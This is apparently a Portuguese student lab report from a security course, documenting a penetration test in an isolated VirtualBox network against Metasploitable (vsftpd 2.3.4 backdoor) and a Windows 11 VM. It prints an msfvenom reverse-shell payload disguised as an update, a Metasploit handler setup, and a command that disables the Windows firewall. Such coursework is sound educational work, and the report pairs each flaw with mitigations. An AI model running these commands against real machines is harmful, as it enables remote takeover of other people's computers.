# Prova 02. Análise de Vulnerabilidades e Simulação de Vetores de Ataque

**Disciplina:** Segurança da Informação, 2º Semestre de 2026
**Instituição:** IFTM, Instituto Federal do Triângulo Mineiro
**Aluno:** Augusto Caixeta
**Professor:** Júnio Moreira (`junio-moreira`)
**Data:** Outubro de 2026

> [!WARNING]
> **Ambiente de laboratório controlado e isolado.** Todas as atividades descritas neste relatório foram **simuladas em máquinas virtuais** do autor, conectadas a uma Rede Interna do VirtualBox sem qualquer ligação com a internet ou com redes de produção. As máquinas alvo são sistemas **intencionalmente vulneráveis**, de propriedade do autor, utilizados exclusivamente para fins acadêmicos e didáticos. Nenhuma técnica foi, em momento algum, aplicada contra sistemas de terceiros. O objetivo é estritamente educacional: compreender vulnerabilidades conhecidas para saber defender-se delas.

## Sumário

1. Introdução e Objetivos
2. Fundamentação Teórica
3. Ambiente de Laboratório
4. Cenário 1. Comprometimento de Infraestrutura Linux (Metasploitable)
5. Cenário 2. Comprometimento de Estação de Trabalho (Windows)
6. Contramedidas e Mitigações
7. Conclusão
8. Vídeo Demonstrativo
9. Referências

## 1. Introdução e Objetivos

Este relatório documenta a execução de um teste de intrusão **controlado e simulado** contra dois alvos hospedados em máquinas virtuais, dentro de um laboratório isolado e sem acesso externo. O trabalho percorreu o ciclo completo de uma auditoria ofensiva, passando pelas fases de reconhecimento, varredura, enumeração, exploração e pós-exploração, sempre sobre alvos de propriedade do próprio autor.

Os objetivos definidos para a atividade foram mapear os serviços expostos em um alvo Linux (Metasploitable) e em um alvo Windows, identificar vulnerabilidades críticas documentadas com referência a CVE, demonstrar de forma controlada os vetores de intrusão até a obtenção de sessões de shell interativas, comprovar o nível de privilégio obtido por meio de comandos de pós-exploração e, sobretudo, propor contramedidas para cada falha estudada.

## 2. Fundamentação Teórica

### 2.1 Análise de Vulnerabilidades

A análise de vulnerabilidades é o processo sistemático de identificar, classificar e priorizar falhas de segurança em sistemas e serviços. Diferencia-se do teste de intrusão por concentrar-se na descoberta e avaliação das falhas, sem necessariamente explorá-las. O teste de intrusão avança sobre essa etapa ao demonstrar o impacto real de cada falha por meio de sua exploração controlada, em ambiente autorizado.

### 2.2 CVE e CVSS

O CVE (Common Vulnerabilities and Exposures) é um identificador único e público atribuído a uma vulnerabilidade conhecida, como por exemplo o CVE-2011-2523. O catálogo é mantido pela corporação MITRE e serve de referência comum entre pesquisadores, fornecedores e ferramentas.

O CVSS (Common Vulnerability Scoring System) é o sistema de pontuação que mede a severidade de uma vulnerabilidade em uma escala de 0 a 10. Falhas com nota igual ou superior a 9,0 são classificadas como críticas, indicando alto potencial de impacto e facilidade de exploração.

### 2.3 Fases de um Teste de Intrusão

O trabalho seguiu as cinco fases clássicas de um teste de intrusão. Na fase de reconhecimento ocorre a coleta inicial de informações sobre o alvo. A varredura realiza o mapeamento de hosts, portas e serviços ativos. A enumeração aprofunda a coleta, extraindo versões de serviços, usuários e compartilhamentos. A exploração utiliza uma vulnerabilidade identificada para obter acesso ao sistema. A pós-exploração comprova o controle obtido, avalia o privilégio alcançado e coleta as evidências do comprometimento.

### 2.4 Ferramentas Utilizadas

| Ferramenta | Função |
|-----------|--------|
| Kali Linux | Distribuição voltada à auditoria de segurança ofensiva |
| Nmap | Scanner de rede, portas e versões de serviço |
| Metasploit Framework | Plataforma de desenvolvimento e execução de exploits |
| Metasploitable 2 | Alvo Linux intencionalmente vulnerável |

## 3. Ambiente de Laboratório

### 3.1 Topologia

As máquinas foram conectadas a uma Rede Interna do VirtualBox nomeada `labsec`, sem acesso à internet, dentro da faixa de endereçamento 192.168.10.0/24. Todo o laboratório é virtual e roda sobre um único host físico do autor.

```
        Rede Interna "labsec" (192.168.10.0/24) — isolada, sem internet

   Kali (Atacante) ------> Metasploitable (Alvo Linux)        Windows (Alvo)
   192.168.10.20           192.168.10.10                      192.168.10.30
```

### 3.2 Máquinas Virtuais

| VM | Papel | Sistema Operacional | IP | Recursos |
|----|-------|---------------------|----|----------|
| Kali Linux | Estação de auditoria | Kali Rolling | 192.168.10.20 | 4 GB RAM, 2 CPU |
| Metasploitable | Alvo Linux | Ubuntu 8.04 (Linux 2.6) | 192.168.10.10 | 1 GB RAM, 1 CPU |
| Windows | Alvo Workstation | Windows 11 24H2 | 192.168.10.30 | 4 GB RAM, 2 CPU |

### 3.3 Configuração da Rede Isolada

Cada máquina foi configurada com o Adaptador 1 conectado à Rede Interna `labsec`. Como a Rede Interna do VirtualBox não disponibiliza servidor DHCP, os endereços foram atribuídos manualmente nas duas pontas. Os comandos de configuração estão reunidos no script [`scripts/setup-rede-lab.sh`](scripts/setup-rede-lab.sh).

No Metasploitable o endereço foi definido com o comando abaixo.

```bash
sudo ifconfig eth0 192.168.10.10 netmask 255.255.255.0 up
```

No Kali o endereço foi atribuído com os comandos a seguir.

```bash
sudo ip addr add 192.168.10.20/24 dev eth0
sudo ip link set eth0 up
```

A conectividade entre atacante e alvo foi validada a partir do Kali com um teste de ping, que retornou os três pacotes transmitidos sem perda, confirmando o isolamento e a comunicação dentro da rede virtual.

```bash
ping -c 3 192.168.10.10
```

![Teste de conectividade por ping entre o Kali e o alvo Linux](evidencias/cenario1/01-ping-conectividade.png)

*Figura 1. Teste de conectividade (ping) entre o Kali e o alvo Linux na rede isolada.*

## 4. Cenário 1. Comprometimento de Infraestrutura Linux (Metasploitable)

> Alvo de laboratório intencionalmente vulnerável (Metasploitable 2), de propriedade do autor, executado em máquina virtual isolada.

### 4.1 Reconhecimento e Varredura

A varredura de portas, versões de serviço e detecção de sistema operacional foi conduzida a partir do Kali com o Nmap. A opção `-sV` solicita a identificação da versão de cada serviço, a opção `-O` realiza a detecção do sistema operacional do alvo e a opção `-n` desativa a resolução de nomes, adequada ao ambiente isolado sem DNS.

```bash
sudo nmap -sV -O -n 192.168.10.10
```

![Varredura Nmap do alvo Linux](evidencias/cenario1/02-nmap-scan.png)

*Figura 2. Varredura Nmap de portas e versões no alvo Metasploitable.*

A varredura retornou vinte e três portas abertas, a maioria executando versões antigas de serviços. O sistema operacional foi identificado como Linux com kernel da série 2.6. Os serviços de maior relevância para a análise estão consolidados na tabela a seguir.

| Porta | Serviço | Versão | Observação |
|-------|---------|--------|-----------|
| 21 | ftp | vsftpd 2.3.4 | Versão associada a backdoor documentado |
| 22 | ssh | OpenSSH 4.7p1 | Versão desatualizada |
| 23 | telnet | Linux telnetd | Protocolo em texto claro |
| 139 e 445 | netbios e smb | Samba 3.x | Associado ao CVE-2007-2447 |
| 6667 | irc | UnrealIRCd | Associado ao CVE-2010-2075 |
| 3306 | mysql | MySQL 5.0.51a | Banco de dados exposto |

### 4.2 Vulnerabilidade Selecionada

A partir dos resultados da enumeração, foi selecionado o serviço vsftpd 2.3.4 na porta 21 como vetor de estudo.

| Campo | Valor |
|-------|-------|
| Serviço | vsftpd 2.3.4 na porta 21/TCP |
| CVE | CVE-2011-2523 |
| CVSS | 10.0, classificada como crítica |
| Tipo | Backdoor com execução remota de código |

Em 2011 o pacote oficial de distribuição do vsftpd 2.3.4 teve seu código fonte comprometido com a inserção de um backdoor. O caso é reconhecido como um exemplo histórico de ataque à cadeia de suprimentos, no qual o comprometimento ocorre na origem do software distribuído aos usuários. É justamente por isso que a versão foi escolhida para o estudo: ela ilustra o risco de software de origem não verificada.

### 4.3 Demonstração da Falha

A demonstração foi conduzida de forma controlada a partir do Kali, acionando o backdoor conhecido presente nessa versão específica e adulterada do vsftpd 2.3.4. O procedimento, amplamente documentado no guia público do Metasploitable 2, evidencia o impacto da falha sem camadas de automação intermediárias.

Estabelecida a conexão com o serviço FTP na porta 21, o servidor respondeu com a saudação `220 (vsFTPd 2.3.4)`, confirmando a versão vulnerável. O envio de credenciais que acionam o gatilho do backdoor faz o serviço passar a escutar em uma porta secundária, à qual se conecta em seguida.

![Shell interativo obtido no alvo Linux](evidencias/cenario1/03-exploit-sessao-root.png)

*Figura 3. Acionamento do backdoor do vsftpd 2.3.4 e shell interativo no alvo.*

A conexão abriu um shell interativo no sistema alvo, sem solicitação de autenticação, caracterizando o comprometimento total daquela máquina virtual de laboratório.

### 4.4 Pós-exploração

Com o shell estabelecido, foram executados comandos de leitura para comprovar o controle do sistema e o nível de privilégio obtido.

```bash
id
whoami
hostname
ifconfig
```

As saídas obtidas foram as seguintes.

```
id
uid=0(root) gid=0(root)
whoami
root
hostname
metasploitable
ifconfig
eth0      Link encap:Ethernet  HWaddr 08:00:27:88:53:2c
          inet addr:192.168.10.10  Bcast:192.168.10.255  Mask:255.255.255.0
          inet6 addr: fe80::a00:27ff:fe88:532c/64 Scope:Link
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
```

![Pós-exploração no alvo Linux](evidencias/cenario1/04-pos-exploracao.png)

*Figura 4. Pós-exploração no alvo Linux: id, whoami, hostname e ifconfig.*

O comando `id` retornou UID igual a zero, o que comprova o comprometimento total do alvo, uma vez que o acesso foi obtido já no nível máximo de privilégio do sistema. O comando `hostname` retornou `metasploitable` e o `ifconfig` apresentou o endereço `192.168.10.10` na interface `eth0`, confirmando que o shell estava em execução dentro da máquina virtual alvo e não na estação atacante.

## 5. Cenário 2. Comprometimento de Estação de Trabalho (Windows)

> Alvo de laboratório: estação Windows 11, versão 24H2, endereço 192.168.10.30, em máquina virtual de propriedade do autor, dentro da mesma rede interna isolada.

A conectividade entre a estação atacante e o alvo foi previamente confirmada por teste de ping a partir do próprio Windows em direção ao Kali, com os quatro pacotes respondidos sem perda.

![Teste de ping do Windows para o Kali](evidencias/cenario2/00-ping-rede-isolada.png)

*Figura 5. Teste de conectividade do alvo Windows para o Kali na rede isolada.*

### 5.1 Preparação do Alvo

Por se tratar de um alvo de laboratório controlado pelo próprio autor, as proteções nativas do Windows foram temporariamente desativadas para permitir a demonstração do vetor de estudo. Em um cenário real essas proteções permaneceriam ativas, como discutido na Seção 6. Pelo Prompt de Comando com privilégio administrativo, o firewall foi desligado nos três perfis.

```
netsh advfirewall set allprofiles state off
```

Em seguida, pela central de Segurança do Windows, foram desativadas a proteção contra violação, a proteção em tempo real, a proteção fornecida pela nuvem e o envio automático de amostras do Microsoft Defender. A desativação da proteção contra violação foi feita em primeiro lugar, pois sem isso as demais seriam reativadas automaticamente.

![Proteção contra violação desativada](evidencias/cenario2/01b-defender-tamper-off.png)

*Figura 6. Desativação da proteção contra violação do Microsoft Defender.*

![Demais proteções do Defender desativadas](evidencias/cenario2/01-defender-desativado.png)

*Figura 7. Demais proteções do Microsoft Defender desativadas no alvo de laboratório.*

### 5.2 Reconhecimento e Varredura

O alvo foi submetido a varredura a partir do Kali.

```bash
sudo nmap -sV -O -n -Pn 192.168.10.30
```

![Varredura Nmap do alvo Windows](evidencias/cenario2/02-nmap-windows.png)

*Figura 8. Varredura Nmap do alvo Windows, com todas as portas filtradas.*

A varredura retornou todas as mil portas analisadas em estado filtrado, sem resposta, indicando que a estação não expunha serviços de rede exploráveis de forma direta. Esse resultado determinou a estratégia de estudo descrita a seguir.

### 5.3 Vetor de Intrusão Selecionado

Diante da ausência de serviços expostos, foi adotada a técnica de shell reverso por meio da geração e execução de um artefato. Em vez de buscar uma porta de entrada no alvo, o método faz com que o próprio alvo estabeleça uma conexão de retorno até a estação atacante, o que contorna a proteção que o firewall oferece contra conexões de entrada. O vetor depende, portanto, da execução voluntária do artefato pelo usuário, o que o torna também um exemplo didático de engenharia social.

| Campo | Valor |
|-------|-------|
| Técnica | Shell reverso via payload Meterpreter |
| Payload | windows/x64/meterpreter/reverse_tcp |
| Ferramentas | msfvenom e Metasploit Framework com o módulo multi/handler |

### 5.4 Geração do Artefato

O artefato executável foi gerado no Kali com o msfvenom. O parâmetro LHOST aponta para o endereço do Kali, que recebe a conexão de retorno, e o parâmetro LPORT define a porta de escuta. O arquivo recebeu um nome de aparência inofensiva para representar o componente de engenharia social do vetor.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.10.20 LPORT=4444 -f exe -o /home/kali/atualizacao.exe
```

A geração produziu um executável de 7680 bytes.

![Geração do artefato com msfvenom](evidencias/cenario2/03-msfvenom-payload.png)

*Figura 9. Geração do artefato executável com o msfvenom.*

### 5.5 Entrega e Execução

Dentro da rede isolada, o artefato foi disponibilizado por um servidor HTTP temporário iniciado no Kali, no diretório que continha o arquivo.

```bash
python3 -m http.server 8000
```

A partir do navegador da estação Windows, o arquivo foi obtido pelo endereço do Kali na rede isolada.

```
http://192.168.10.20:8000/atualizacao.exe
```

![Download do artefato na estação Windows](evidencias/cenario2/03b-download-artefato.png)

*Figura 10. Download do artefato na estação Windows a partir do servidor HTTP do Kali.*

Antes da execução, foi preparado no Kali o ouvinte responsável por receber a conexão de retorno, por meio do módulo multi/handler do Metasploit, configurado com os mesmos parâmetros do payload.

```
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.20
set LPORT 4444
run
```

Com o ouvinte ativo, o artefato foi executado na estação Windows. No mesmo instante o Kali recebeu a conexão de retorno e estabeleceu uma sessão Meterpreter interativa com o alvo.

![Sessão Meterpreter estabelecida](evidencias/cenario2/04-meterpreter-sessao.png)

*Figura 11. Sessão Meterpreter interativa estabelecida com o alvo Windows.*

### 5.6 Pós-exploração

Com a sessão estabelecida, foram executados comandos de leitura para comprovar o controle do sistema e o nível de privilégio obtido.

```
sysinfo
getuid
ipconfig
```

As saídas obtidas foram as seguintes.

```
sysinfo
Computer        : TARGET-WIN-11
OS              : Windows 11 24H2+ (10.0 Build 26300)
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

getuid
Server username: TARGET-WIN-11\VM User

ipconfig
Interface 6
Name            : Intel(R) PRO/1000 MT Desktop Adapter
IPv4 Address    : 192.168.10.30
IPv4 Netmask    : 255.255.255.0
```

![Pós-exploração no alvo Windows](evidencias/cenario2/05-pos-exploracao-windows.png)

*Figura 12. Pós-exploração no Windows: sysinfo, getuid e ipconfig.*

O comando `sysinfo` confirmou a identidade e a versão do sistema operacional comprometido. O comando `getuid` indicou que a sessão foi obtida no contexto do usuário `VM User` da estação. O comando `ipconfig` apresentou o endereço `192.168.10.30` na interface de rede, confirmando que a sessão correspondia à máquina virtual alvo pretendida.

## 6. Contramedidas e Mitigações

Como o propósito do trabalho é defensivo, cada falha estudada é acompanhada de sua respectiva mitigação.

| Vulnerabilidade | Mitigação |
|-----------------|-----------|
| vsftpd 2.3.4 (CVE-2011-2523) | Atualização para uma versão oficial íntegra, verificação de hashes dos pacotes antes da instalação, segmentação da rede e substituição do FTP por SFTP |
| Serviços legados como Telnet e rlogin | Desativação dos protocolos em texto claro e adoção do SSH para acesso remoto |
| Execução de artefato no Windows (shell reverso) | Manutenção do Microsoft Defender e do firewall ativos, uso de antivírus com análise de comportamento, aplicação do princípio do menor privilégio nas contas de usuário, bloqueio de execução de arquivos de origem não confiável e conscientização do usuário contra engenharia social |

## 7. Conclusão

O trabalho demonstrou, de ponta a ponta e em ambiente de laboratório isolado, o ciclo de um teste de intrusão em dois alvos virtuais distintos. No Cenário 1 o alvo Linux foi comprometido pela exploração de um backdoor presente em uma versão adulterada do vsftpd, resultando em acesso imediato no nível de root. No Cenário 2 o alvo Windows, que não apresentava serviços expostos, foi comprometido por um shell reverso, no qual um artefato executado na própria estação estabeleceu uma sessão remota interativa com a estação atacante.

Os dois cenários evidenciam princípios centrais da segurança da informação. O Cenário 1 mostra o risco de utilizar software desatualizado e de origem não verificada, já que uma única dependência comprometida permitiu o controle total do sistema. O Cenário 2 mostra que a ausência de serviços expostos não torna uma estação invulnerável, pois a execução de um arquivo malicioso pelo próprio usuário contorna as defesas de perímetro. Em ambos os casos, as contramedidas apontam para a mesma direção, a saber, atualização constante, redução da superfície de ataque, menor privilégio e atenção ao fator humano.

## 8. Vídeo Demonstrativo

O vídeo demonstrativo das duas simulações, realizadas no ambiente de laboratório isolado, está disponível em: https://youtu.be/X_vv0IWQT2Q

## 9. Referências

MITRE. CVE-2011-2523. Disponível em https://cve.mitre.org

NIST. National Vulnerability Database. Disponível em https://nvd.nist.gov

Rapid7. Metasploitable 2 Exploitability Guide.

Documentação oficial do Nmap. Disponível em https://nmap.org/book

## Estrutura do Repositório

```
.
├── README.md
├── .gitignore
├── .gitattributes
├── evidencias
│   ├── cenario1
│   │   ├── 01-ping-conectividade.png
│   │   ├── 02-nmap-scan.png
│   │   ├── 03-exploit-sessao-root.png
│   │   └── 04-pos-exploracao.png
│   └── cenario2
│       ├── 00-ping-rede-isolada.png
│       ├── 01-defender-desativado.png
│       ├── 01b-defender-tamper-off.png
│       ├── 02-nmap-windows.png
│       ├── 03-msfvenom-payload.png
│       ├── 03b-download-artefato.png
│       ├── 04-meterpreter-sessao.png
│       └── 05-pos-exploracao-windows.png
└── scripts
    └── setup-rede-lab.sh
```
